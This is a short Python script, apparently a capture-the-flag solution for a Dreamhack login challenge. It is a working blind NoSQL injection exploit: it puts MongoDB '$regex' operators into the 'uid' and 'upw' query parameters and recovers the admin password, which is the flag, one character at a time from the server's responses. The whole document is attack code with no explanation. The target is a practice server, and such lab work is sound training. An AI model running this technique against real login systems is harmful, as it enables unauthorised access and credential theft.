import requests
import string

URL = "http://host8.dreamhack.games:8290/login"

charset = string.ascii_letters + string.digits

def safe_regex(s):
    result = ""
    for ch in s:
        result += f"[{ch}]"
    return result

prefix = "DH{"

for i in range(32):
    for ch in charset:
        test = prefix + ch

        params = [
            ("uid[$regex]", "^a"),
            ("upw[$regex]", "^" + safe_regex(test)),
        ]

        r = requests.get(URL, params=params)

        if "admin" in r.text:
            prefix += ch
            print("[+]", prefix)
            break

print("FLAG =", prefix + "}")